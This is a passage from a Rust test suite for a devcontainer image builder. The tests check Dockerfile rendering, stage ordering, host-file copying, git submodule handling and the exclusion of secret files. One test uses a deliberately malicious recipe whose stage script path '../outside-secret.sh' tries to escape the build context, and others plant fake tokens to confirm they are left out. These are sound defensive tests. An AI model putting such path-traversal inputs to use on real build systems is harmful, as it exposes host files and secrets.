        assert_eq!(output.failure_text(), "stderr detail\nstdout detail\n");
    }

    #[test]
    fn render_from_scratch_generates_dockerfile_with_one_run_per_stage() {
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let df = render_dockerfile_from_scratch(&recipe);
        assert!(df.contains("FROM debian:12-slim"));
        assert!(df.contains("COPY stages/install-curl.sh"));
        assert!(df.contains("USER root"));
        assert!(df.contains("RUN chmod +x /tmp/ah-vm-build/install-curl-script.sh"));
    }

    #[test]
    fn render_with_sibling_preserves_body_and_appends_stages() {
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let body = "FROM debian:12\nRUN apt-get update\n";
        let df = render_dockerfile_with_sibling(body, &recipe);
        assert!(df.starts_with("FROM debian:12\nRUN apt-get update"));
        assert!(df.contains("# probe-stage: install-curl"));
        assert!(df.contains("COPY stages/install-curl.sh"));
    }

    #[test]
    fn render_share_copies_project_source_to_mnt_tag() {
        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let df = render_dockerfile_from_scratch(&recipe);
        assert!(df.contains("RUN mkdir -p /mnt"));
        assert!(df.contains("COPY --chown=agent:agent _ah_shares/workspaces /mnt/workspaces"));
        assert!(df.trim_end().ends_with("WORKDIR /home/agent/agent-harbor"));
        assert!(df.contains("USER root\nRUN chmod +x /tmp/ah-vm-build/bootstrap-script.sh"));
        assert!(df.contains("USER agent\nRUN AH_PROJECT_BUILD_ROOT='/home/agent/agent-harbor'"));
        assert!(df.contains("AH_PROJECT_SOURCE_ROOT='/mnt/workspaces'"));
        assert!(df.contains("QUOTED_VALUE='can'\"'\"'t fail'"));
        assert!(df.contains("/tmp/ah-vm-build/bootstrap-script.sh"));
    }

    #[test]
    fn render_embedded_share_copies_project_source_to_build_root() {
        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[stage.env]
AH_PROJECT_SOURCE_ROOT = "/mnt/workspaces"
AH_PROJECT_BUILD_ROOT = "/home/agent/agent-harbor"
AH_PROJECT_SOURCE_IS_EMBEDDED_CONTEXT = "1"

[[stage.share]]
host = "."
tag = "workspaces"
mode = "ro"

[output]
tags = ["latest"]
"#,
        )
        .unwrap();
        let df = render_dockerfile_from_scratch(&recipe);
        assert!(
            df.contains("COPY --chown=agent:agent _ah_shares/workspaces /home/agent/agent-harbor")
        );
        assert!(
            df.contains(
                "RUN mkdir -p '/mnt' && ln -s '/home/agent/agent-harbor' '/mnt/workspaces'"
            )
        );
    }

    #[test]
    fn output_env_is_persisted_in_generated_devcontainer_image() {
        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[stage.env]
BUILD_ONLY = "stage"

[output]
tags = ["latest"]

[output.env]
AH_NIX_DEVSHELL = "lean"
AH_AGENT_NIX_DEVELOP = "auto"
"#,
        )
        .unwrap();

        let df = render_dockerfile_from_scratch(&recipe);

        let bootstrap_run = df
            .lines()
            .find(|line| {
                line.starts_with("RUN BUILD_ONLY='stage' ")
                    && line.contains("AH_RECIPE_STAGE_DEFINITION_SHA256='")
                    && line.ends_with(" /tmp/ah-vm-build/bootstrap-script.sh")
            })
            .expect("stage environment and definition identity must qualify bootstrap RUN");
        assert!(!bootstrap_run.contains("chmod"));
        assert!(df.contains("ENV AH_AGENT_NIX_DEVELOP=\"auto\""));
        assert!(df.contains("ENV AH_NIX_DEVSHELL=\"lean\""));
    }

    #[test]
    fn test_recipe_lowering_dockerfile_matches_vm_stage_order() {
        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "demo-dc"
description = "layered"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[layer3.stage]]
name = "project-image"
script = "stages/l3-repair.sh"
user = "root"

[layer3.stage.idempotence.check]
script = "stages/l3-check.sh"

[layer3.stage.idempotence.repair]
script = "stages/l3-repair.sh"

[layer3.stage.idempotence.verify]
script = "stages/l3-verify.sh"

[layer3.stage.env]
PROJECT_ENV = "layer3"

[[layer4.stage]]
name = "starting-point"
script = "stages/l4-repair.sh"
user = "root"

[layer4.stage.idempotence.check]
script = "stages/l4-check.sh"

[layer4.stage.idempotence.repair]
script = "stages/l4-repair.sh"

[layer4.stage.idempotence.verify]
script = "stages/l4-verify.sh"

[layer4.stage.env]
POINT_ENV = "layer4"

[output]
tags = ["latest"]
"#,
        )
        .expect("layered devcontainer recipe parses");

        let vm_order = recipe
            .execution_stages()
            .into_iter()
            .map(|stage| stage.name.as_str())
            .collect::<Vec<_>>();
        assert_eq!(vm_order, vec!["project-image", "starting-point"]);

        let df = render_dockerfile_from_scratch(&recipe);
        let l3_pos = df.find("# stage: project-image").expect("Layer-3 stage rendered");
        let l4_pos = df.find("# stage: starting-point").expect("Layer-4 stage rendered");
        assert!(
            l3_pos < l4_pos,
            "Dockerfile lowering must preserve VM execution order:\n{df}"
        );

        for stage in ["project-image", "starting-point"] {
            let bundled_copy = format!(
                "COPY [\"_ah_stage_actions/{stage}/\",\"/tmp/ah-vm-build/stages/{stage}/\"]"
            );
            assert_eq!(
                df.matches(&bundled_copy).count(),
                1,
                "Dockerfile must install one stage-owned action directory for {stage}:\n{df}"
            );
            let check = df
                .find(&format!("/tmp/ah-vm-build/stages/{stage}/check.sh"))
                .unwrap_or_else(|| panic!("{stage} check script rendered"));
            let repair = df
                .find(&format!("/tmp/ah-vm-build/stages/{stage}/repair.sh"))
                .unwrap_or_else(|| panic!("{stage} repair script rendered"));
            let verify = df
                .find(&format!("/tmp/ah-vm-build/stages/{stage}/verify.sh"))
                .unwrap_or_else(|| panic!("{stage} verify script rendered"));
            assert!(
                check < repair && repair < verify,
                "Dockerfile must lower {stage} as check -> repair -> verify:\n{df}"
            );
        }
        assert!(
            !df.lines().any(|line| {
                line.starts_with("COPY stages/l3-") || line.starts_with("COPY stages/l4-")
            }),
            "explicit action scripts must not consume one Docker layer per phase:\n{df}"
        );
        assert!(
            df.contains("RUN PROJECT_ENV='layer3' AH_RECIPE_STAGE_DEFINITION_SHA256='")
                && df.contains("sh -eu -c"),
            "Layer-3 env must be preserved in Dockerfile lowering:\n{df}"
        );
        assert!(
            df.contains("RUN POINT_ENV='layer4' AH_RECIPE_STAGE_DEFINITION_SHA256='"),
            "Layer-4 env must be preserved in Dockerfile lowering:\n{df}"
        );
    }

    #[test]
    fn render_only_mode_materialises_dockerfile_and_scripts() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("install-curl.sh"),
            "#!/bin/sh\napt-get install -y curl\n",
        );
        write_file(&root.join("README.md"), "not needed in no-share context\n");
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.build_skipped);
        assert_eq!(outcome.image_tag, "demo-dc:latest");
        assert!(ctx.path().join("Dockerfile").is_file());
        assert!(ctx.path().join("stages").join("install-curl.sh").is_file());
        assert!(!ctx.path().join("README.md").exists());
        assert!(outcome.dockerfile.contains("FROM debian:12-slim"));
    }

    #[test]
    fn render_only_mode_materialises_stage_host_files() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(&root.join("stages").join("bootstrap.sh"), "#!/bin/sh\n");
        write_file(
            &root.join("helpers").join("project-common.sh"),
            "#!/bin/sh\necho common\n",
        );
        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[[stage.host_file]]
source = "helpers/project-common.sh"
dest = "/tmp/ah-vm-build/helpers/project-common.sh"
mode = "0755"

[[stage.host_file]]
source = "helpers/missing-optional.sh"
dest = "/tmp/ah-vm-build/helpers/missing-optional.sh"
optional = true

[output]
tags = ["latest"]
"#,
        )
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        assert!(
            ctx.path()
                .join("_ah_host_files")
                .join("bootstrap")
                .join("0")
                .join("project-common.sh")
                .is_file()
        );
        assert!(outcome.dockerfile.contains(
            r#"COPY ["_ah_host_files/bootstrap/0/project-common.sh","/tmp/ah-vm-build/helpers/project-common.sh"]"#
        ));
        assert!(
            outcome
                .dockerfile
                .contains("RUN chmod '0755' '/tmp/ah-vm-build/helpers/project-common.sh'")
        );
        assert!(
            !outcome.dockerfile.contains("missing-optional"),
            "optional missing host files must not leave broken COPY lines"
        );
    }

    #[test]
    fn private_stage_host_files_are_copied_for_the_non_root_stage_user() {
        run_logged_docker_test("private-host-file-copy-ownership", |log| {
            let tmp = tempfile::tempdir()?;
            let root = tmp.path();
            write_file(&root.join("stages/bootstrap.sh"), "#!/bin/sh\n");
            write_file(&root.join("helpers/private-carrier"), "private\n");
            write_file(&root.join("helpers/ordinary-tool"), "#!/bin/sh\n");
            let recipe = Recipe::from_str(
                r#"
[recipe]
name = "host-file-ownership"
description = "host file ownership regression fixture"
output_image_pattern = "host-file-ownership"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[[stage.host_file]]
source = "helpers/private-carrier"
dest = "/tmp/ah-vm-build/private-carrier"
mode = "0600"

[[stage.host_file]]
source = "helpers/ordinary-tool"
dest = "/tmp/ah-vm-build/ordinary-tool"
mode = "0755"

[output]
tags = ["latest"]
"#,
            )?;
            let context = tempfile::tempdir()?;
            let outcome = build_devcontainer_image(
                &recipe,
                root,
                "host-file-ownership:latest",
                &DockerBuildOptions {
                    build_context_dir: Some(context.path().to_path_buf()),
                    render_only: true,
                    ..Default::default()
                },
            )?;
            writeln!(log, "Dockerfile:\n{}", outcome.dockerfile)?;

            let private_copy = outcome
                .dockerfile
                .lines()
                .find(|line| line.contains("private-carrier\"]"))
                .context("private carrier COPY instruction was missing")?;
            anyhow::ensure!(
                private_copy
                    == r#"COPY --chown=agent ["_ah_host_files/bootstrap/0/private-carrier","/tmp/ah-vm-build/private-carrier"]"#,
                "private carrier COPY did not assign ownership to the non-root stage user: {private_copy}"
            );

            let ordinary_copy = outcome
                .dockerfile
                .lines()
                .find(|line| line.contains("ordinary-tool\"]"))
                .context("ordinary host-file COPY instruction was missing")?;
            anyhow::ensure!(
                ordinary_copy
                    == r#"COPY ["_ah_host_files/bootstrap/1/ordinary-tool","/tmp/ah-vm-build/ordinary-tool"]"#,
                "ordinary 0755 host file unexpectedly changed ownership behavior: {ordinary_copy}"
            );
            Ok(())
        });
    }

    // The `strip` binary invoked by `strip=true` host_file processing is a
    // GNU/binutils tool that ships on Linux/macOS but not on Windows. There is
    // no equivalent on Windows in the standard toolchain, and the assertion
    // (stripped executable is smaller than source) has nothing to check without
    // it. Gate to the platforms where the toolchain is available.
    #[cfg(any(target_os = "linux", target_os = "macos"))]
    #[test]
    fn render_only_mode_strips_requested_host_file_executables() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(&root.join("stages").join("bootstrap.sh"), "#!/bin/sh\n");
        // A recipe may name only files beneath its checkout, so the test
        // executable is copied in first.
        let exe = std::env::current_exe().expect("current test executable");
        let source = root.join("bin").join(exe.file_name().unwrap());
        std::fs::create_dir_all(root.join("bin")).unwrap();
        std::fs::copy(&exe, &source).expect("copy the test executable in");
        let source_size = std::fs::metadata(&source).expect("source metadata").len();
        let recipe = Recipe::from_str(&format!(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[[stage.host_file]]
source = "{}"
dest = "/tmp/ah-vm-build/current-test-exe"
mode = "0755"
strip = true

[output]
tags = ["latest"]
"#,
            source.display()
        ))
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        let copied = ctx
            .path()
            .join("_ah_host_files")
            .join("bootstrap")
            .join("0")
            .join(source.file_name().unwrap());
        let copied_size = std::fs::metadata(&copied).expect("stripped copy metadata").len();
        assert!(outcome.build_skipped);
        assert!(
            copied_size < source_size,
            "strip=true should reduce executable host-file context size; source={source_size}, copied={copied_size}"
        );
    }

    #[test]
    fn render_only_mode_rejects_available_submodule_missing_clean_gitlink_commit() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        write_file(
            &root.join(".gitmodules"),
            r#"[submodule "platform"]
	path = platform
	url = https://github.com/agent-harbor/platform.git
"#,
        );
        std::fs::create_dir_all(root.join("platform")).unwrap();
        run_git(root, &["init"]);
        run_git(root, &["config", "user.name", "AH Test"]);
        run_git(root, &["config", "user.email", "ah-test@example.invalid"]);
        run_git(root, &["config", "commit.gpgsign", "false"]);
        run_git(&root.join("platform"), &["init"]);
        run_git(&root.join("platform"), &["config", "user.name", "AH Test"]);
        run_git(
            &root.join("platform"),
            &["config", "user.email", "ah-test@example.invalid"],
        );
        write_file(
            &root.join("platform").join("README.md"),
            "platform fixture\n",
        );
        run_git(&root.join("platform"), &["add", "README.md"]);
        run_git(
            &root.join("platform"),
            &["commit", "-m", "platform fixture"],
        );

        const MISSING_COMMIT: &str = "d694b30b3787cf1a399ea67da0b9790595e4fc6a";
        run_git(root, &["add", ".gitmodules", "stages/bootstrap.sh"]);
        run_git(
            root,
            &[
                "update-index",
                "--add",
                "--cacheinfo",
                &format!("160000,{MISSING_COMMIT},platform"),
            ],
        );
        run_git(root, &["commit", "-m", "superproject fixture"]);

        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let error = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap_err();

        match error {
            DockerBuildError::SourceSubmoduleMissingCommit {
                path,
                commit,
                local_checkout,
            } => {
                assert_eq!(path, PathBuf::from("platform"));
                assert_eq!(commit, MISSING_COMMIT);
                assert_eq!(local_checkout, root.join("platform"));
            }
            other => panic!("expected SourceSubmoduleMissingCommit, got {other:?}"),
        }
        assert!(
            !ctx.path().join("Dockerfile").exists(),
            "submodule validation must fail before rendering or copying the Docker context"
        );
    }

    #[test]
    fn render_only_mode_blocks_traversal_script_before_copying_outside_context() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().join("recipe");
        let context_parent = tmp.path().join("contexts");
        let context_dir = context_parent.join("ctx");
        std::fs::create_dir_all(&root).unwrap();
        write_file(
            &tmp.path().join("outside-secret.sh"),
            "#!/bin/sh\necho leaked-host-file\n",
        );

        let malicious = r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "steal"
script = "../outside-secret.sh"
user = "root"

[output]
tags = ["latest"]
"#;

        if let Ok(recipe) = Recipe::from_str(malicious) {
            let _ = build_devcontainer_image(
                &recipe,
                &root,
                "demo-dc:latest",
                &DockerBuildOptions {
                    build_context_dir: Some(context_dir),
                    render_only: true,
                    ..Default::default()
                },
            );
        }

        assert!(
            !context_parent.join("outside-secret.sh").exists(),
            "stage.script traversal must not copy host files outside the generated Docker context"
        );
        let err = Recipe::from_str(malicious)
            .expect_err("stage.script traversal should be rejected at the recipe boundary");
        assert!(format!("{err}").contains("script"), "got: {err}");
    }

    #[test]
    fn render_only_mode_skips_nix_result_symlinks() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink("/nix/store/not-copied", root.join("result-2")).unwrap();
        }
        #[cfg(not(unix))]
        {
            write_file(&root.join("result-2"), "not copied\n");
        }
        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(outcome.build_skipped);
        assert!(!ctx.path().join("result-2").exists());
    }

    #[test]
    fn fallback_share_context_excludes_local_secret_dotfiles() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        write_file(&root.join(".env"), "AH_TOKEN=host-secret\n");
        write_file(
            &root.join(".npmrc"),
            "//registry.example/:_authToken=secret\n",
        );
        write_file(
            &root.join(".gitmodules"),
            r#"[submodule "platform"]
	path = platform
	url = git@example.invalid:platform.git
"#,
        );

        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        let share = ctx.path().join("_ah_shares").join("workspaces");
        assert!(
            !share.join(".env").exists(),
            "fallback VM share context must not copy local env secret files"
        );
        assert!(
            !share.join(".npmrc").exists(),
            "fallback VM share context must not copy package registry credentials"
        );
        assert!(
            !ctx.path().join(".env").exists(),
            "root Docker context must not copy local env secret files"
        );
        assert!(
            share.join(".gitmodules").is_file(),
            "fallback contexts still need declarative submodule metadata"
        );
    }

    // This test asserts on the exact byte content of gitlink files that get
    // rewritten by `normalize_submodule_gitdirs`. Those rewrites use
    // `PathBuf::display()`, which yields OS-native separators (`\` on
    // Windows, `/` elsewhere), while the assertions hardcode POSIX
    // separators. The Docker context these files land in is later consumed
    // by a Linux Docker daemon, so on Linux/macOS the assertion matches the
    // committed behavior; on Windows the string form differs from the
    // committed expectation and there is no host-side git flow that reads
    // these files. Gate the test to the platforms whose separator matches
    // the invariant; the underlying rewrite continues to run on Windows and
    // any Docker build there sends its context to a Linux daemon that
    // accepts either separator style.
    #[cfg(any(target_os = "linux", target_os = "macos"))]
    #[test]
    fn render_only_mode_preserves_git_metadata_but_skips_other_dotdirs() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        write_file(&root.join(".direnv").join("cache"), "not copied\n");
        write_file(
            &root.join(".gitmodules"),
            r#"[submodule "platform"]
	path = platform
	url = git@example.invalid:platform.git
"#,
        );
        write_file(
            &root.join("platform").join(".git"),
            "gitdir: ../../.repo/projects/agent-harbor.git/modules/platform\n",
        );

        #[cfg(unix)]
        {
            let git_store = tmp.path().join("actual.git");
            let object_store = tmp.path().join("objects.git");
            let alternate_store = tmp.path().join("alternate.git");
            write_file(&git_store.join("HEAD"), "ref: refs/heads/dev\n");
            write_file(
                &git_store.join("modules").join("platform").join("HEAD"),
                "ref: refs/heads/main\n",
            );
            write_file(
                &git_store.join("modules").join("platform").join("config"),
                "[core]\n\tworktree = ../../../../../agent-harbor/platform\n",
            );
            write_file(&object_store.join("objects").join("marker"), "objects\n");
            write_file(
                &object_store.join("objects").join("info").join("alternates"),
                &format!("{}\n", alternate_store.join("objects").display()),
            );
            write_file(
                &alternate_store.join("objects").join("marker"),
                "alternate-marker\n",
            );
            write_file(
                &alternate_store.join("objects").join("aa").join("bbbb"),
                "alternate\n",
            );
            std::os::unix::fs::symlink(object_store.join("objects"), git_store.join("objects"))
                .unwrap();
            std::os::unix::fs::symlink(&git_store, root.join(".git")).unwrap();
        }
        #[cfg(not(unix))]
        {
            write_file(&root.join(".git").join("HEAD"), "ref: refs/heads/dev\n");
            write_file(
                &root.join(".git").join("modules").join("platform").join("HEAD"),
                "ref: refs/heads/main\n",
            );
            write_file(
                &root.join(".git").join("modules").join("platform").join("config"),
                "[core]\n\tworktree = ../../../../../agent-harbor/platform\n",
            );
        }

        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        let share = ctx.path().join("_ah_shares").join("workspaces");
        assert_eq!(
            std::fs::read_to_string(share.join(".git").join("HEAD")).unwrap(),
            "ref: refs/heads/dev\n"
        );
        assert!(share.join(".git").join("modules").join("platform").join("HEAD").is_file());
        assert_eq!(
            std::fs::read_to_string(share.join("platform").join(".git")).unwrap(),
            "gitdir: ../.git/modules/platform\n"
        );
        assert!(
            std::fs::read_to_string(
                share.join(".git").join("modules").join("platform").join("config")
            )
            .unwrap()
            .contains("worktree = ../../../platform\n")
        );
        #[cfg(unix)]
        {
            assert!(share.join(".git").join("objects").join("marker").is_file());
            assert_eq!(
                std::fs::read_to_string(share.join(".git").join("objects").join("marker")).unwrap(),
                "objects\n",
                "duplicate alternate objects must not overwrite already-copied objects"
            );
            assert!(share.join(".git").join("objects").join("aa").join("bbbb").is_file());
            assert!(!share.join(".git").join("objects").join("info").join("alternates").exists());
            assert!(
                !std::fs::symlink_metadata(share.join(".git").join("objects"))
                    .unwrap()
                    .file_type()
                    .is_symlink()
            );
        }
        assert!(!share.join(".direnv").exists());
    }

    #[test]
    fn render_only_mode_git_context_omits_nested_untracked_artifacts() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        write_file(
            &root.join("stages").join("bootstrap.sh"),
            "#!/bin/sh\necho bootstrap\n",
        );
        write_file(
            &root.join("platform").join("src").join("lib.rs"),
            "pub fn fixture() {}\n",
        );
        write_file(
            &root.join("platform").join("target").join("debug").join("artifact"),
            "linux build output must not enter the context\n",
        );
        write_file(&root.join("scratch.txt"), "ordinary untracked file\n");
        write_file(
            &root.join("scripts").join("support.sh"),
            "#!/bin/sh\necho recipe support\n",
        );
        run_git(root, &["init"]);
        run_git(root, &["config", "user.name", "AH Test"]);
        run_git(root, &["config", "user.email", "ah-test@example.invalid"]);
        run_git(root, &["config", "commit.gpgsign", "false"]);
        run_git(root, &["add", "stages/bootstrap.sh", "platform/src/lib.rs"]);
        run_git(root, &["commit", "-m", "tracked source fixture"]);
        write_file(
            &root.join("platform").join("src").join("lib.rs"),
            "pub fn fixture() { /* dirty */ }\n",
        );

        let recipe = Recipe::from_str(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"
cache_key_inputs = ["scripts/support.sh"]

[[stage.share]]
host = "."
tag = "workspaces"
mode = "ro"

[output]
tags = ["latest"]
"#,
        )
        .unwrap();
        let ctx = tempfile::tempdir().unwrap();
        let outcome = build_devcontainer_image(
            &recipe,
            root,
            "demo-dc:latest",
            &DockerBuildOptions {
                build_context_dir: Some(ctx.path().to_path_buf()),
                render_only: true,
                ..Default::default()
            },
        )
        .unwrap();

        assert!(outcome.build_skipped);
        let share = ctx.path().join("_ah_shares").join("workspaces");
        assert!(share.join("platform").join("src").join("lib.rs").is_file());
        assert_eq!(
            std::fs::read_to_string(share.join("platform").join("src").join("lib.rs")).unwrap(),
            "pub fn fixture() { /* dirty */ }\n",
            "tracked dirty source content must enter the project context"
        );
        assert!(
            std::fs::read_to_string(share.join(PRECOMPUTED_DIRTY_PATCH))
                .unwrap()
                .contains("dirty"),
            "project contexts must carry a snapshot-computed dirty patch for mounted VM fallbacks"
        );
        assert!(
            !share.join("platform").join("target").join("debug").join("artifact").exists(),
            "nested untracked build output must not enter project devcontainer contexts"
        );
        assert!(
            !share.join("scratch.txt").exists(),
            "ordinary untracked files must not enter cross-environment contexts"
        );
        assert!(
            share.join("scripts").join("support.sh").is_file(),
            "recipe-declared support inputs are copied even before they are committed"
        );
        assert!(share.join(".git").join("HEAD").is_file());
    }

    #[test]
    fn render_only_mode_projects_nested_tracked_recipe_context() {
        run_logged_docker_test("nested-tracked-recipe-context", |log| {
            let tmp = tempfile::tempdir().context("create nested recipe fixture")?;
            let root = tmp.path();
            let recipe_root = root.join("packaging/devcontainers/agents-base");
            write_file(&root.join("README.md"), "repository-only root file\n");
            write_file(
                &recipe_root.join("Dockerfile"),
                "FROM scratch\nCOPY scripts/probe.sh /probe.sh\n",
            );
            write_file(&recipe_root.join("scripts/probe.sh"), "clean probe\n");
            write_file(&recipe_root.join("hooks/README.md"), "clean hooks\n");
            #[cfg(unix)]
            {
                std::os::unix::fs::symlink(
                    "../scripts/probe.sh",
                    recipe_root.join("hooks/probe-link"),
                )?;
            }

            run_git(root, &["init"]);
            run_git(root, &["config", "user.name", "AH Test"]);
            run_git(root, &["config", "user.email", "ah-test@example.invalid"]);
            run_git(root, &["config", "commit.gpgsign", "false"]);
            run_git(root, &["add", "."]);
            run_git(root, &["commit", "-m", "nested recipe fixture"]);

            write_file(
                &recipe_root.join("scripts/probe.sh"),
                "dirty tracked probe\n",
            );
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt as _;

                std::fs::set_permissions(
                    recipe_root.join("scripts/probe.sh"),
                    std::fs::Permissions::from_mode(0o755),
                )?;
                std::fs::remove_file(recipe_root.join("hooks/probe-link"))?;
                std::os::unix::fs::symlink("README.md", recipe_root.join("hooks/probe-link"))?;
            }
            write_file(&recipe_root.join("hooks/README.md"), "dirty staged hooks\n");
            run_git(
                root,
                &["add", "packaging/devcontainers/agents-base/hooks/README.md"],
            );
            write_file(
                &recipe_root.join("untracked-secret"),
                "must not enter Docker context\n",
            );
            write_file(
                &recipe_root.join("target/debug/private-artifact"),
                "must not enter Docker context\n",
            );
            write_file(&root.join("outside-untracked"), "outside recipe subtree\n");
            #[cfg(unix)]
            let recipe_input = {
                let alias = root.join("recipe-alias");
                std::os::unix::fs::symlink("packaging/devcontainers/agents-base", &alias)?;
                alias
            };
            #[cfg(not(unix))]
            let recipe_input = recipe_root.clone();

            let recipe = Recipe::from_str(
                r#"
[recipe]
name = "nested-dc"
description = "nested recipe context fixture"
output_image_pattern = "nested-dc"

[base]
kind = "devcontainer"
image = "scratch"
family = "linux-test"

[[stage]]
name = "probe"
script = "scripts/probe.sh"
user = "root"
cache_key_inputs = ["hooks/README.md"]

[output]
tags = ["latest"]
"#,
            )
            .context("parse nested recipe fixture")?;
            let context = tempfile::tempdir().context("create Docker context")?;
            let outcome = build_devcontainer_image(
                &recipe,
                &recipe_input,
                "nested-dc:latest",
                &DockerBuildOptions {
                    build_context_dir: Some(context.path().to_path_buf()),
                    render_only: true,
                    ..Default::default()
                },
            )
            .context("render nested tracked Docker context")?;
            writeln!(
                log,
                "recipe_root={}\ncontext={}\ndockerfile={}",
                recipe_input.display(),
                context.path().display(),
                outcome.dockerfile
            )?;

            anyhow::ensure!(outcome.build_skipped, "render-only build must be skipped");
            anyhow::ensure!(
                std::fs::read_to_string(context.path().join("scripts/probe.sh"))?
                    == "dirty tracked probe\n",
                "unstaged tracked bytes were not projected exactly"
            );
            anyhow::ensure!(
                std::fs::read_to_string(context.path().join("hooks/README.md"))?
                    == "dirty staged hooks\n",
                "staged tracked bytes were not projected exactly"
            );
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt as _;

                anyhow::ensure!(
                    std::fs::metadata(context.path().join("scripts/probe.sh"))?
                        .permissions()
                        .mode()
                        & 0o777
                        == 0o755,
                    "unstaged executable mode was not projected exactly"
                );
                let projected_link = context.path().join("hooks/probe-link");
                anyhow::ensure!(
                    std::fs::symlink_metadata(&projected_link)?.file_type().is_symlink()
                        && std::fs::read_link(&projected_link)? == Path::new("README.md"),
                    "unstaged symlink identity or target was not projected exactly"
                );
            }
            anyhow::ensure!(
                outcome
                    .dockerfile
                    .starts_with("FROM scratch\nCOPY scripts/probe.sh /probe.sh\n"),
                "tracked sibling Dockerfile was not rendered"
            );
            anyhow::ensure!(
                !context.path().join("packaging").exists()
                    && !context.path().join("README.md").exists(),
                "nested context retained paths outside the recipe subtree"
            );
            anyhow::ensure!(
                !context.path().join("untracked-secret").exists()
                    && !context.path().join("target").exists()
                    && !context.path().join("outside-untracked").exists(),
                "untracked files entered the nested Docker context"
            );
            anyhow::ensure!(
